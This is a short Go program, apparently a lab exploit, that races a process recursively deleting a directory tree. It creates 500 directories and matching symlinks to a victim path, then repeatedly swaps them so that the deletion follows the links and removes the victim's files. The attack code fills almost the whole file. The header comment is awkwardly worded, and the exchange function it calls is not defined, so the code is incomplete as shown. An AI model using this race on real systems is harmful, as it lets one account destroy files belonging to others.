// Race courses an account that does not want a directory of its own removed
// safely: it makes directories in TREE, and keeps exchanging each one with a
// link to VICTIM, so that whoever removes TREE may remove what VICTIM has. It
// runs on a target of the lab.
package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strconv"
)

func main() {
	if err := race(os.Args[1], os.Args[2], os.Args[3]); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
}

func race(tree, links, victim string) error {
	const n = 500
	for i := range n {
		name := strconv.Itoa(i)
		if err := os.MkdirAll(filepath.Join(tree, name, "a", "b"), 0o755); err != nil {
			return err
		}
		if err := os.Symlink(victim, filepath.Join(links, name)); err != nil {
			return err
		}
	}
	fmt.Println("ready")
	for {
		for i := range n {
			name := strconv.Itoa(i)
			// fails once the directory is gone, or no longer ours
			exchange(filepath.Join(tree, name), filepath.Join(links, name))
		}
	}
}
